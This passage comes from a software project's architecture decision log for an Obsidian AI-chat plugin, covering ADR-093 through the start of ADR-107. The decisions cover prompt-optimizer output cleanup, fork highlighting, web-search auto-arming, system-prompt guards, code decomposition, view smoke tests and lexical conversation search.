**Alternatives rejected:** keeping the in-conversation preview (the reported problem — it reads as a chat turn and coupled optimize-to-send); a transient in-input Undo chip in addition to native undo (offered; the maintainer chose native-undo-only, accepting the Android gap); a custom (non-native) undo so ⌘Z is unnecessary (would not integrate with ⌘Z / shake, which the maintainer explicitly wanted).

**Consequence:** Optimizing a prompt is now a quiet, in-place rewrite the user reviews in the input box and sends (or undoes) themselves — no transcript clutter, no forced send. Android users lack an easy revert (documented). The Send button briefly widens to fit the "Optimizing…" label.

### ADR-094 — Optimizer output must be the bare prompt (output-only instruction + deterministic cleanup)

**Status:** Active (follows ADR-093)

**Context:** With ADR-093 the optimizer result is dropped straight into the input box, so it must be *only* the rewritten prompt. But the optimizer sends the template body (plus the framework instruction) as the user message with an **empty system prompt** — nothing told the model to suppress conversational wrapper. A chatty model (e.g. gpt-4o-mini) returned the CO-STAR rewrite wrapped in `Sure! Here's how you can restructure your prompt…:`, surrounding `---` rules, and a closing `With this structure in place, your prompt is now well-defined…` — all of which then landed in the input box.

**Decision:** Constrain the output at the source and clean up deterministically.
- **Output-only instruction.** A shared `OUTPUT_ONLY_INSTRUCTION` is appended to the optimizer's user message (both the inline `optimizeText` and the `run()` command path). It's appended to the **user message, not sent as a system role** — the optimizer utility path (`callUtility`) would push a system message even to OpenAI reasoning models, which reject one, so the user-message slot is the compatible place. It forbids preamble, sign-off, explanation, opener phrases ("Sure"/"Here's"/…), quotes, code fences, and horizontal rules.
- **Deterministic safety net.** A pure `cleanOptimizedOutput()` post-processes the result: unwrap a surrounding code fence, drop a single leading conversational preamble line (opener word + trailing colon — an optimized prompt never opens that way, so it can't remove real content), and strip leading/trailing standalone horizontal rules. Trailing prose is left to the instruction (deterministic trailing-sentence removal is too prone to eating real content).
- Both live in a new **obsidian-free `services/promptOptimizerText.ts`** so the cleanup is unit-tested directly (`tests/promptOptimizer.test.ts`), matching the repo's pure-module-plus-tests pattern.

**Alternatives rejected:** sending the instruction as a **system prompt** (breaks on reasoning models via `callUtility`); aggressively scrubbing trailing sentences with a regex (high false-positive risk on legitimate final instructions); editing the example optimizer templates only (the user's own template is arbitrary and can't be relied on — the constraint must come from code).

**Consequence:** The optimizer returns a clean, ready-to-send prompt regardless of the user's template or how chatty the model is; residual fences/rules/preamble are stripped as a fallback. If a small model still leaks a trailing sentence despite the instruction, that's the remaining gap — addressable with more scrubbing if it recurs.

*(ADR-095 is the selection-toolbar assistant-scope hardening — `resolveSingleAssistantMessage()` — which lives on a separate branch; see that branch's decisions.md.)*

### ADR-096 — Fork selection is trimmed so the source-side fork-origin mark can be re-found

**Status:** Active

**Context:** A user reported that after forking a passage, the **source** conversation no longer showed the blue fork-origin highlight, the tap-to-open inline fork summary anchor, or scrolled to the branched span from the "Forked from" link — while the fork itself was created fine. All three depend on one thing: `repaintForkOrigins` re-finding the branched text in the source message (via `findRange`, `full.indexOf(text)` over the concatenated text-node data) and painting a `<pythia-fork>` mark; the "Forked from" link and the anchor both key off that painted `.p-fork-origin[data-fork-id]`. Root cause: `onFavoriteSelection` stores `sel.toString().trim()` but `onForkConversation` stored the **untrimmed** `sel.toString()`. `Selection.toString()` can carry a block-boundary newline or content-edge whitespace that the concatenated data never contains, so `indexOf` returns −1 and the mark never paints. Favorites (trimmed) worked; forks didn't. The bug is latent (present in 2.0.4 too — `ui/HighlightPainter.ts` is byte-identical between 2.0.4 and 2.0.7), which is why a single-word fork worked but a phrase with edge whitespace did not.

**Decision:** Two robustness fixes, since a fork's origin mark must survive imperfect stored data:
1. **Trim the selection** at both ends of its lifecycle: `onForkConversation` stores `sel.toString().trim()` (matching favorites), and `repaintForkOrigins` trims `forkedFromSelection` when searching — so forks **already saved** untrimmed paint on the next render (no migration).
2. **Occurrence-index fallback:** `repaintForkOrigins` (`ui/HighlightPainter.ts`) now falls back to the **first** occurrence when the stored `occurrenceIndex` doesn't resolve — `findRange(text, occ) ?? findRange(text, 0)`. This is the case that actually explains the reported single-word failure: a fork of a short word that **repeats** in the message (e.g. "SSIH") records a non-zero index; favorites in the same conversation were unique phrases (index 0), so they painted while the fork silently didn't. A visible mark on the first occurrence beats none (it restores the blue highlight, the tap-to-open anchor, and the "Forked from" scroll-to-span); the fallback only triggers when the exact index fails, so a valid index is unaffected.

A `debugMode`-gated diagnostic in `sidebar.ts`'s `repaintForkOrigins` logs each fork's stored text/index and whether its mark actually landed, so a still-broken branch-back is traceable without guessing. Regression tests in `tests/HighlightPainter.test.ts` cover both the edge-whitespace and out-of-range-index cases.

**Alternatives rejected:** a one-time data migration to rewrite stored selections (unnecessary — trimming/fallback at search time fixes old forks for free); making `findRange` whitespace-**insensitive** by normalizing whitespace runs on both sides (fixes multi-block selections too, but changes matching semantics for favorites and risks over-matching — deferred unless multi-block forks prove to need it); repainting fork origins *after* `paintCitations` to align the DOM state (favorites paint before citations and work, so citation timing isn't the differentiator — not pursued).

**Consequence:** Forking a repeated short word (or a whitespace-padded selection) now paints the accent fork-origin mark in the source, restoring the tap-to-open anchor and the "Forked from" scroll-to-span. If the fallback lands on the wrong occurrence of a repeated word, the mark is at least visible on that word. **Known limitations (traceable via the debug log):** a selection spanning *multiple* blocks carries interior newlines that trimming can't remove; and if the stored selection genuinely isn't present in the rendered text (e.g. it captured an adjacent citation chip's number), even the fallback can't find it — both would need the deferred whitespace-normalizing `findRange` or repainting after citations.

### ADR-097 — `#`-mention picker drills into folders in place (Option A)

**Status:** Active

**Context:** Typing `#` in the prompt input opens `ui/InlineSuggest.ts`, a flat dropdown of matching folders (max 3) and notes (filled to 8). A folder match could only be *attached wholesale* (`getFilesInFolder` — the whole recursive subtree) on Enter/tap; there was no way to look inside a folder and pick individual files. The request was to let the user open a matched folder — via ArrowRight on desktop, a swipe on mobile — and browse its files.

**Decision:** Add an in-place drill-down (Option A of three considered — the others were an inline accordion and Miller/two-pane columns). The picker keeps a `folderStack`; empty = the flat global search, and descending pushes a folder whose contents (subfolders + `.md`/`.pdf` files, filtered by the still-typed fragment) replace the list, prefixed by a **back** row and an explicit **"Attach all (N)"** row. Interaction model, chosen to keep ArrowRight and swipe the *same* gesture while staying non-breaking:
- **ArrowRight / swipe-left / trailing › chevron** = drill into the highlighted folder.
- **ArrowLeft / swipe-right / the back row** = step up one level (ArrowLeft at the top level is *not* consumed, so it still moves the textarea caret).
- **Enter / tap on a folder** = attach the whole folder, exactly as before — drilling is purely additive.
On each drill or back step the typed fragment is cleared (`clearFragment` leaves the bare `#`), because the fragment that matched the folder name would match nothing inside it; further typing then filters within the level. Drilling lands the selection on the first content row (past back/attach-all). The single-column design needs no extra width — important in a narrow Obsidian sidebar — and the swipe handlers (horizontal-dominant, ≥40px) mirror the arrow keys so mobile has parity. Three i18n keys added to both locales (`inlineAttachAll`, `inlineDrillTooltip`, `inlineBackTooltip`).

**Alternatives rejected:** inline accordion expansion (collides with the 8-item cap, eats horizontal room with indentation, and horizontal swipe reads as "move sideways" not "unfold" — weak mobile story); Miller/two-pane columns (wants width the sidebar rarely has; heaviest for a lightweight autocomplete).

**Consequence:** Folders are browsable without leaving the input. Mouse-only users get the › chevron and back row (no keyboard/swipe needed); keyboard and touch users get symmetric drill/back gestures. Not unit-tested — the behavior is DOM/layout- and vault-mock-heavy (the scroll-into-view even depends on `offsetTop`/`clientHeight`, which the DOM stub reports as 0); the entry-building split into pure `buildGlobalEntries`/`buildFolderEntries` keeps it reviewable. **Known limitation:** deep subtrees are browsed one level at a time; the per-level content cap is ~20 rows (scrollable), and folders with more are filtered by typing rather than paged.

### ADR-098 — Header icon order and a right edge the "+" never leaves

**Status:** Active

**Context:** The header packed the conversation name (flex-grow) first, then `[model][link][history][delete][+]`. Two problems: the requested order differs, and the "+" new-conversation button visibly *jumped* between the main view and the "all conversations" history overlay. Root cause of the jump: the undocumented, unstyled `.pythia-template-label` div was created as the header's **last** flex child, so whenever a conversation had a template it rendered "Template: X" *after* the "+", shoving the button leftward — while the history overlay (a separate `.p-history-head`) had no such label, so its "+" sat at the true right edge. The two overlay/main frames also had different left padding (`--s2` vs `--s3`).

**Decision:** Reorder the header left→right to **history · name (grows) · rename · link · delete · [ctx chip] · model · new**, per the maintainer's spec (chosen layout: name absorbs the flex space, so the action cluster and the "+" stay pinned to the right — the rename pencil now lives in that right cluster, not glued to the name). To make the "+" position invariant:
1. The **"+" is always the last flex child.** The name's `.p-title-group` (`flex: 1`) absorbs all free space, so showing/hiding any other control (model, link, delete, ctx chip) shrinks the name area, never moves the "+".
2. The **template caption is removed from the flex row** — `.pythia-template-label` is now `position: absolute` (centered along the header's bottom edge), so it can never displace the "+".
3. The **history-overlay header frame matches the main header** exactly (same `padding: s2 s2 s2 s3`), so toggling the overlay leaves the "+" at an identical x.
Empty state (no active conversation) keeps only **history · name · +** — rename/link/delete are `display:none` and the model badge was already hidden by `updateModelBadge`; `deleteConvBtn` became a stored field so `renderHeader` can gate it too.

**Alternatives rejected:** pencil glued to the name on the left (maintainer chose the conventional title-left / actions-right cluster instead); giving the history overlay the full icon set (most of it is irrelevant to a list view — kept minimal `[← back][title][+]`, only the frame aligned); leaving the template label in-flow but reordered (any in-flow position still displaces a neighbor when it toggles — absolute is the only stable fix).

**Consequence:** The "+" holds one position across empty/active states and across the main/history views. The rename pencil moved from inside the title group to the right cluster. Not unit-tested (pure DOM/CSS layout); verified by reading the flex model — the single `flex:1` name group is the only grow region, and the "+" is terminal in both headers. **Known limitation:** the absolute template caption is centered on the header's bottom edge and truncates at 60% width; a very long template name shows only its head.

### ADR-099 — Web search auto-arms on time-sensitive sends

**Status:** Active

**Context:** The Tavily `web_search` tool was offered to the model *only* when the per-conversation research globe was toggled on (`conversation.researchMode`, default off), gated identically in three places — the tool list ([ToolHandler.getToolDefinitions](../services/ToolHandler.ts)), each provider's request, and the recency nudge in [ContextBuilder.buildSystemPrompt](../services/ContextBuilder.ts). So with the globe off the model had *no* search tool and answered from memory with no signal it could have searched. The maintainer's report — "when I'd expect it, it doesn't fire" — is exactly this: a question needing current info sent in a conversation whose globe was never lit. The plumbing was otherwise sound (`tool_choice` auto, 25 tool rounds, `WebSearchService` never throws).

**Decision:** Auto-arm `web_search` for a **single send** when the research toggle is off, the outgoing message reads as time-sensitive, and a Tavily key is set — chosen over "always available, model decides" and "just make the toggle eager" (maintainer picked auto-arm). Mechanism:
- A pure, unit-tested heuristic `looksTimeSensitive(text, currentYear)` ([services/webSearchHeuristics.ts](../services/webSearchHeuristics.ts)) matches whole-word recency/uncertainty cues (latest, current, now, news, price, version, "who is the", …) and any year ≥ the current one. Conservative by design: a false positive costs only an unused tool in the request, while the failure we're fixing is false *negatives*.
- At send time `sendMessage` computes `autoArmedSearch` and passes an **armed shallow clone** `{ ...conv, researchMode: true }` to `streamMessage` for that turn only. The provider reads `conversation` read-only and the assistant reply is appended by sidebar's own callbacks over the *original* `conv`, so nothing armed is ever persisted — the globe stays off after the turn. The same effective flag feeds the two `allowedToolNames` gates so an armed search is actually permitted to execute.
- The globe **pulses** (`.is-auto-armed`, a 2× accent keyframe) so the auto-arm is visible without flipping the persistent toggle.
- Trigger wording strengthened in *all* modes (not just auto-arm): the tool description and the recency nudge now say to search *before* answering whenever a fact can change or can't be verified, and to prefer a needless search over a confidently outdated answer.
- New setting `webSearchAutoArm` (default **on**; `Object.assign` merge backfills it for existing users), so a user who doesn't want unprompted Tavily calls can disable it while keeping the manual globe.

**Alternatives rejected:** "always available when a key is set" (removes the failure entirely but hits Tavily on the model's judgment in every conversation — more credit exposure than the maintainer wanted); mutating `conv.researchMode` transiently instead of cloning (a debounced/`onComplete` save mid-send would persist it — `saveData` serializes the whole object, so a transient field leaks); a heuristic that also parses relative dates/NER (heavier, and the cue+year set already covers the reported cases).

**Consequence:** Search now fires on time-sensitive questions without the user remembering the globe, while the persistent toggle still forces eager+grounded research when they want it, and both are opt-outable. **Known limitations:** the heuristic is English/German-cue and keyword-based, so an oblique time-sensitive question with no cue word and no year still won't auto-arm (the manual globe remains the fallback); and auto-arm only *offers* the tool — the model can still decline to call it.

### ADR-100 — Suppress the assistant's closing save-as-note / continue offer

**Status:** Active

**Context:** With capable models (e.g. Opus), long answers — a book summary was the reported case — reliably ended with a boilerplate solicitation: *"Would you like me to save this as a structured note in your vault, or continue with the next section?"* Every turn. The `DEFAULT_SYSTEM_PROMPT` never asks for this; it is emergent, driven by the "integrated into the user's personal knowledge base" framing plus the visible note-writing tools (`create_note`/…), which the model reads as an invitation to offer saving. It also appears under a *custom* system prompt, so patching the default text alone wouldn't fix it.

**Decision:** Add a `NO_SOLICITATION_INSTRUCTION` constant and always append it as its own part in `ContextBuilder.buildSystemPrompt`, after the (default or custom) system-prompt block. It tells the model to stop when the substantive answer is complete and not to tack on an offer to save/export/format-as-note or a "shall I continue?" proposal — while explicitly exempting a genuine clarifying question the model needs answered to do the current task, so real disambiguation isn't gagged. Applied unconditionally rather than behind a setting because `buildSystemPrompt(conversation)` takes only the conversation (no settings handle), the behavior is near-universally unwanted, and the guard is scoped narrowly; a per-conversation or global opt-out can be threaded later if a user wants the offers back. Only the chat path is affected — summary/title/optimizer generations use their own prompts, not `buildSystemPrompt`.

**Alternatives rejected:** editing `DEFAULT_SYSTEM_PROMPT` only (misses custom-prompt conversations, where the behavior also shows); removing the KB-framing / hiding the note tools (they're wanted — the goal is to stop the *unsolicited offer*, not the capability); a settings toggle (rejected for now — needs a `buildSystemPrompt` signature change to reach settings, and the default everyone wants is "suppressed").

**Consequence:** Replies end at the answer. The exact-output `buildSystemPrompt` tests were updated to expect the always-present guard (it now sits between the system-prompt block and any summary/excerpt parts), plus a test asserting the guard is present. **Known limitation:** it's a prompt-level nudge, not a hard filter — a model may still occasionally close with an offer; and it's unconditional, so a user who *wants* the save prompt has no toggle yet.

### ADR-102 — "Good for" model guidance in the picker (hover on desktop, two-tap on touch)

**Status:** Active

**Context:** Users struggle to choose a model; the popover showed only name, context window, and a "Reasoning" tag — insider signals. Of three options considered (see backlog #119 for the deferred task-first picker), the curated per-model "good for" example line was chosen as lowest-risk. The maintainer further ruled out capability jargon: "deep reasoning / fast / slow" is meaningless to most users, so the descriptor style is **recognizable example tasks** ("Long chapters, in-depth comparisons" / "Quick facts, short rewrites") a user matches their own intent against.

**Decision:** Add a plain-language example line under every model row. Constraints from the maintainer:
- **Smaller text**, and **revealed on demand** — desktop shows it on `:hover` (gated `@media (hover: hover)`), so the list stays scannable; the row grows to a second line only while hovered.
- **Touch two-tap:** on a coarse pointer (`matchMedia("(hover: none), (pointer: coarse)")`), the first tap *arms* the row (reveals the example + a "Tap again to select" hint) without selecting; a second tap on the same row confirms. Tapping a different row moves the armed state. Desktop keeps first-click-selects.
- **Every model** in `MODEL_CATALOG` has an entry — enforced by `tests/modelGuidance.test.ts` (present, non-empty, en + de, no stale ids).
The strings live in `models/modelGuidance.ts` as a per-id `{ en, de }` map, **not** in the `t()` table: the natural lookup is by model id (dynamic), which the dead-key i18n test can't see, so a dedicated map localizes it via a new `getLang()` helper without tripping that check. Row markup split into a `.p-model-pop-line` (name/tag/ctx/check) plus `.p-model-pop-good` / `.p-model-pop-taphint`; the row became a flex column.

**Alternatives rejected:** capability descriptors (deep reasoning/fast — the jargon the maintainer rejected); human-persona or everyday-scale metaphors (memorable but risk reading as condescending in a knowledge tool, and metaphor emoji would break the "no emoji icons" design rule); always-visible examples (clutters the list — the maintainer wanted hover/tap reveal); routing the strings through `t()` with dynamic keys (breaks the dead-key test).

**Consequence:** A lost user hovers (or taps) a model and reads what it's for in their own words, in their UI language. **Known limitations:** the examples are curated prose that must be kept sensible as the catalog changes (the test only enforces presence, not accuracy); the desktop hover-reveal grows the row, a small reflow within the scrollable popover; and the two-tap touch flow adds one tap on mobile (mitigated by the explicit "Tap again to select" hint).

### ADR-101 — Global custom instructions (settings-driven, appended to the system prompt)

**Status:** Active

**Context:** Users wanted to add their own standing guidance (tone, formatting, always-avoid rules) without editing each conversation's system prompt, and to see the plugin's built-in behavior guidance rather than have it be invisible. A full editable-rule registry was considered (see the design discussion) but carries the heavy costs — per-rule migration reconciliation, snapshot-vs-live semantics, three-layer precedence, and the risk of users breaking app-contract instructions (the `⟦cite:…⟧` markers and tool descriptions the app parses). The chosen slice is the cheap 80%: one global free-text field, ChatGPT-style.

**Decision:** Add a `customInstructions: string` setting (default `""`; `Object.assign` merge backfills existing users). `buildSystemPrompt(conversation, customInstructions = "")` appends it, when non-empty, inside a `<custom_instructions>` block placed **after** the conversation's own system prompt and **before** the no-solicitation guard and any summary/excerpt/recency parts — so it reads as user guidance layered on the persona. Threaded from settings at the two call sites (`BaseProvider.resolveUserContent` for the real send, `sidebar` for the context-inspector token estimate, so the estimate stays accurate). App-contract instructions (grounding/web citation markers, tool descriptions, `<recent_context>`) remain hard-coded and are deliberately **not** surfaced as editable — only free-form style/behavior guidance is user-owned. The no-solicitation guard stays always-on (ADR-100), not converted to a toggle.

**Alternatives rejected:** an editable rule *registry* with per-rule toggles and per-conversation/template scope (deferred — that's where migration, snapshot semantics, and layering all concentrate; revisit on demand); surfacing the built-in contract instructions as editable defaults (they're plumbing the app parses — editing them silently breaks citations/source lists); per-conversation rather than global (global is the simpler default; the per-conversation `systemPrompt` field already exists for conversation-specific needs).

**Consequence:** Users get always-on custom guidance in one box, kept in a labeled `<custom_instructions>` block. **Trade-offs to keep in mind:** the text is added to every request (tokens on every turn, counted by the context-budget estimate) and changes the cached system-prompt prefix (editing it invalidates Anthropic prompt-cache hits until the next warm-up); and it's *live*, not snapshotted — an edit applies to all conversations, old and new, on their next turn.

### ADR-103 — Controller extraction is the standing pattern for decomposing the view and plugin, guarded by a file-size ratchet

**Status:** Active

**Context:** `sidebar.ts` (3,735 lines, ~105 methods) and `main.ts` (951 lines) are god-objects, while the rest of the codebase is cleanly factored — the provider layer (`BaseProvider` template method + `LLMRouter`, ADR-045/ADR-051), the pure `services/persistence.ts`, and `ConversationStore`. The view already has the right decomposition pattern in two places: `NavigatorController` and `OptimizationController` are extracted controllers driven by a `Deps` interface (the plugin, specific DOM elements, and callbacks back into the view), and #94 already lifted `buildUI` sub-steps and `CodeBlockDecorator`/`DeleteFileModal` out. A side-by-side comparison with a peer plugin (obsidian-similarity, which keeps every file small behind ports/adapters) made the gap concrete: Pythia's *process* discipline (CI, tests, docs, provider abstraction) is ahead, but its *structural* discipline is undermined by the two UI/entry monoliths — and nothing stopped them re-growing.

**Decision:** Treat controller extraction as the standing convention and give it a guardrail, rather than tolerating the monoliths or rewriting them wholesale.
1. **Pattern:** further view/plugin decomposition uses the existing `Deps`-interface + callback controller shape (as `NavigatorController`/`OptimizationController`). Cohesive method+field clusters move into `ui/` controllers; methods called from `main.ts` stay as thin delegating facades on the view so an extraction PR never touches `main.ts`.
2. **Sequence:** many small, behaviour-preserving, individually-green PRs, risk-ascending — History → Summary/Inspector → Fork → Selection → Header → TranscriptRenderer → Composer/Send (the 270-line `sendMessage` last). Then `main.ts` splits into `SecretStore` / `PluginDataStore` / `ConversationService` / `ViewManager`, and an `AppContainer` composition root lets `ConversationStore` own the conversations array instead of reaching into `plugin.conversations`.
3. **Guardrail:** a file-size ratchet (`scripts/check-file-size.mjs`, wired into CI ahead of the build) — a 600-line default for every `.ts`, with explicit grandfathered ceilings for `sidebar.ts`/`main.ts` that may only be lowered as extractions land. A new file over the default, or a grandfathered file grown past its ceiling, fails CI.

The per-PR roadmap is tracked as engineering-review #120–#123. **PR0 (this change)** establishes the guardrail and the first *tested seam* of the riskiest target before touching it: `services/sendPolicy.ts` lifts `sendMessage`'s two pure post-turn trigger predicates (`shouldGenerateTitle`, `shouldGenerateChapterName`) behind characterization tests, because the method is too DOM- and plugin-entangled to instantiate in a unit test and its trigger conditions (the message-count boundary, the date-name regex) are exactly what a careless extraction silently breaks.

**Alternatives rejected:** an ESLint `max-lines` rule instead of the custom script — it can't express per-file grandfathered ceilings, so a single global cap either fails immediately on the monoliths or is set so high it never bites; a big-bang rewrite of `sidebar.ts` — the value is in small, reviewable, individually-shippable steps (how #94 already worked), not one unreviewable diff; introducing an MVVM layer or UI framework — violates the hard rule against a framework mount, and the repo's own callback-controller pattern is already sufficient; writing a full end-to-end characterization test of `sendMessage` now — impractical (≈50-field view, heavy mocking) and a test that re-implements the logic would be tautological, so the pure predicates are pinned instead.

**Consequence:** new features start decomposed; the two monoliths can only shrink (CI enforces it); and the eventual `SendController` extraction inherits a tested core. Costs: a small indirection (the predicates now live in a module) and the per-PR discipline of lowering the ratchet ceilings. Each later extraction earns its own short ADR only if it makes a non-obvious structural choice; the routine mechanical moves are tracked in engineering-review, not here.

### ADR-104 — `AppContainer` composition root + `ConversationStore` owns the conversation list

**Status:** Active

**Context:** #121 split `main.ts` into services (`SecretStore`/`PluginDataStore`/`ConversationService`/`ViewManager`) but they were still constructed inline in `onload`, and `plugin.conversations` was a plain array that `ConversationStore` mutated directly — the bidirectional coupling flagged when comparing Pythia to obsidian-similarity's ports/adapters design. This is the last step of the ADR-103 roadmap (engineering-review #122).

**Decision:** Introduce `appContainer.ts` as the single composition root, and invert conversation ownership.
1. **Composition root:** `AppContainer.create(plugin)` is an **async factory** (not a plain constructor) because `loadPluginData()` must run *before* the provider services are built — they read the freshly-decrypted API keys — which a constructor can't sequence. It constructs `PluginDataStore` → `await loadPluginData()` → the providers/router/`TemplateLoader`/`NoteWriter`/`WebSearchService`/`ToolHandler`/`PromptOptimizerService`/`SecretStore`/`ConversationService`/`ViewManager`, in the original order, and exposes them as `readonly` fields. `onload` shrinks to `new ConversationStore(this)` + `this.container = await AppContainer.create(this)` + register view/commands/events.
2. **Getter delegation:** the plugin keeps `plugin.llmRouter` / `plugin.conversationStore` / … working via getters returning `this.container?.X`, so none of the ~dozens of `this.plugin.X` call sites across the controllers changed. Zero ripple.
3. **Ownership inversion:** `ConversationStore` now holds `private _conversations` and is the sole owner; `getAll()` returns the live array, `setAll()` replaces it (the only writer of the reference — used by `loadPluginData` and persist-time eviction). `plugin.conversations` becomes `get`/`set` accessors delegating to the store, ending the bidirectional coupling.

`ConversationStore` is deliberately **not** built inside `AppContainer` and is a direct plugin field: it owns the list and must exist *before* `AppContainer.create()` runs `loadPluginData` (whose `plugin.conversations = loaded` write flows through the accessor into the store). Constructing it first in `onload` satisfies that ordering without a bootstrap hack.

**Alternatives rejected:** a synchronous `AppContainer` constructor (can't express the load-before-providers ordering); routing `plugin.X` through `plugin.container.X` at every call site (a large, risky ripple across every controller — the getters avoid it entirely); building `ConversationStore` inside the container (creates a chicken-and-egg with `loadPluginData`, which writes conversations before the container exists); keeping the bidirectional coupling (leaves two owners of the array — the exact smell this step removes).

**Consequence:** one place wires the services; the conversation list has a single owner; `plugin.conversations` is a thin accessor. The `ConversationStore` unit tests were updated to seed via the store's own array (`store.getAll().push(...)`) rather than a plugin field. **Known limitation / caveat:** this touches the plugin's load/lifecycle path, which has no unit coverage and could not be runtime-tested in this environment — it is verified by `tsc` + lint + build + the 434-test suite and by preserving construction order exactly; a smoke-test on plugin load is recommended.

### ADR-105 — View-render smoke tests: mount the real view headlessly against a stubbed `obsidian`

**Status:** Active

**Context:** The 2.1.2 regression (#124 — summary cards + context inspector stopped rendering on conversation open) shipped past a green 438-test unit suite because the *view render path* had zero automated coverage. Every controller and service is unit-tested, but nothing exercised "open a conversation → the expected surfaces appear in the DOM." The decomposition made this gap worse in one sense: `renderMessages` is now a thin coordinator whose whole job is to *call* the controllers in the right place, and that wiring — the exact thing #124 broke — is invisible to controller-level unit tests (the controllers themselves were fine; the view stopped calling them). This is the top watch-item from the obsidian-similarity engineering comparison: strong unit discipline, but no integration coverage of the surface a user actually sees.

**Decision:** Add `tests/viewRender.test.ts` — presence-of-surface smoke tests that mount the **real** `PythiaSidebarView` and a **real** (headless) plugin, then assert the major surfaces exist in the DOM after opening a seeded conversation. Deliberately scoped to *does the surface mount*, not pixels or interactions — the cheapest check that catches this bug class.
1. **Stubbed `obsidian` via alias, not per-test factory.** The `obsidian` npm package is types-only (`"main": ""`), so it can't load at runtime; suites that mount the real view pull the whole `obsidian` surface transitively through `main.ts`/`sidebar.ts`. A shared `tests/mocks/obsidian.ts` stub is wired in with a Vitest `resolve.alias` (`/^obsidian$/`). Suites that declare their own `vi.mock("obsidian")` still shadow the alias, so existing tests are unaffected.
2. **`.ts` preferred over `.js` in the resolver.** `main.js` (the esbuild bundle) sits next to `main.ts`; Vite's default extension order would resolve a bare `../main` import to the bundle (which does a runtime `require("obsidian")` that bypasses the stub). `resolve.extensions` lists `.ts` first so tests hit source.
3. **Obsidian DOM helpers polyfilled onto `Element.prototype`.** Obsidian augments elements with `createDiv`/`createEl`/`empty`/`setText`/`addClass`/… at runtime; happy-dom gives bare elements, so the test installs the subset the view calls before mounting.
4. **Single-render flow, fresh plugin per test.** Tests seed exactly one conversation and let `onOpen` auto-select it — the real "open the sidebar" path, one full-rebuild render. A fresh plugin per test (`beforeEach`) is essential: a shared store leaves prior conversations around, so `onOpen` renders once *before* the test's own render, and the second pass repopulates the inspector via the reference-pills refresh — masking exactly the missing-first-render regression the test exists to catch. This was found the hard way: the first draft (shared plugin) passed even with the bug reintroduced.

**Validation:** the suite was verified by *reintroducing* #124 (removing the two populate calls from `renderMessages`) and confirming the two regression tests fail while the other three stay green — a test that can't fail on the bug is worthless.

**Alternatives rejected:** controller-level tests of `renderSummaryCards()`/`refresh()` in isolation (they'd pass — the controllers were never broken; only the view's call site was); a full Obsidian integration harness / snapshot tests (a brittle maintenance tar pit, far more than the bug class warrants); leaving it to manual smoke-testing (what let #124 ship). **Consequence:** the highest-value coverage gap from the engineering review is closed with a reusable fixture; add a scenario here whenever a new surface must render on open/switch.

### ADR-106 — Conversation search: lexical TF-IDF over content, not semantic embeddings

**Status:** Active

**Context:** The conversation picker (`ConversationSuggestModal`) matched only `"${name}  [${date}]"` through Obsidian's `FuzzySuggestModal` — a user could find a past conversation by its *title* but not by anything discussed inside it. The motivating idea was to rank conversations by a *similarity score* so relevance, not an exact title match, surfaces the right one — modelled on [obsidian-similarity](https://github.com/jorammillenaar/obsidian-similarity), which does on-device semantic search.

We read that plugin's source to ground the choice. It runs `@huggingface/transformers` (transformers.js — **not** TensorFlow.js) with Xenova ONNX MiniLM models (384-dim; `all-MiniLM-L6-v2` English default, `paraphrase-multilingual-MiniLM-L12-v2` for other languages), WebGPU-or-WASM, the model **downloaded from HuggingFace on first run** and cached (inference is local; the initial fetch is not). Around that: an iframe-isolated model host, document chunking, an Int8-quantized packed binary vector index (`embeddings-<modelId>.bin`), and hash-based (`contentHash`/`updatedAt`) incremental re-indexing. A capable but substantial subsystem (~dozen+ files).

**Decision:** Ship **lexical TF-IDF** ranking, reusing the existing `services/noteRelevance.ts` scorer (already IDF-weighted per ADR-043 and already powering note chunking + `#` suggestions). New pure module `services/conversationSearch.ts`:
1. **Weighted haystack per conversation** = title (repeated ×3 so a name hit outranks a passing body mention) + **LLM `summaryText`** + all message bodies.
2. `rankConversations(queryTokens, …)` — empty query → recency order (unchanged default); non-empty → score-descending, zero-score conversations dropped.
3. `bestMatchSnippet(...)` — the best-matching message line, shown muted under each result so the *why* is visible.

Wired into all three conversation-search surfaces (they were each title-substring only):
- **In-panel history view (F10)** and **anchored quick switcher (F9)** in `ui/HistoryController.ts` — the primary "Gespräche" surfaces with the "Suchen…" box. Empty query keeps the date-grouped, fork-indented listing; a non-empty query switches to a **flat, relevance-ranked list** (best match first) with a match snippet per row. Haystacks are memoized per open (`haystackFor`), so keystrokes only re-score. The quick switcher's `addRow` gained a `snippetTokens` param that skips the title-substring gate in ranked mode (else content-only matches would be dropped).
- **Command-palette picker (`ConversationSuggestModal`)** — switched from `FuzzySuggestModal` to `SuggestModal` with a custom `getSuggestions` (mirrors `CommandHubModal`).

`FavoritesSuggestModal` stays fuzzy (short labels, no content to search).

**Why lexical wins here specifically:** (a) conversations are *long* — the concept is almost always present as a literal word somewhere, so lexical recall is far higher than in the short-note case embeddings were built for; (b) **folding in the LLM summary buys the cheap half of semantic recall for free** — the model's own paraphrasing ("automobile", "Fahrzeug") already sits in the summary, so a query word the messages never used can still match; (c) zero new deps, instant, offline, mobile-safe, private — none of the embeddings machinery, and no "download a model from a third-party host on first run" asterisk in a bilingual (DE/EN) vault where the multilingual model is the slower one.

**Alternatives rejected:** *transformers.js embeddings now* (option analysed in full above — the large subsystem earns little over summary-augmented lexical for long documents; held as the documented Phase-2 seam if real usage shows cross-language recall gaps, e.g. English query against a German chat); *TensorFlow.js / Universal Sentence Encoder* (dated, English-first, ~25 MB model, flaky WebGL in the webview — transformers.js dominates it on every axis, which is why obsidian-similarity itself uses transformers.js); *keeping title-only fuzzy* (the actual gap).

**Consequence:** conversation search now ranks by content relevance with a visible match snippet, at near-zero cost. **Watch-item:** if cross-language or true-synonym recall becomes a frequent miss, add a semantic layer using obsidian-similarity's proven design — iframe-isolated transformers.js, chunk-level max-pairwise cosine, Int8-quantized packed index, `contentHash` incremental — rather than reinventing it. Tests: `tests/conversationSearch.test.ts` (haystack title-weighting + summary-synonym recall, ranking/filtering, snippet extraction/truncation).

### ADR-107 — One conversation-search surface: fold the quick switcher into the history panel, opened by a header loupe

**Status:** Active

**Context:** After ADR-106, there were *three* conversation-search entry points: the header-title click opened an anchored **quick switcher** popover (`.p-switcher`), the far-left header icon opened the full **history panel** (`.p-history`), and the command palette opened a modal. The switcher and the panel did nearly the same thing (search + browse conversations) with two separate code paths and two visual treatments — redundant, and the title-click affordance (`Name ▾`) was an easy-to-miss, non-obvious way to reach search.

**Decision:** Collapse the two in-view surfaces into one.
1. **Header icon → loupe.** The far-left header button's icon changes from `history` to `search` (`HeaderController`), tooltip → "Search conversations" / "Gespräche durchsuchen". It still opens the same `.p-history` overlay.
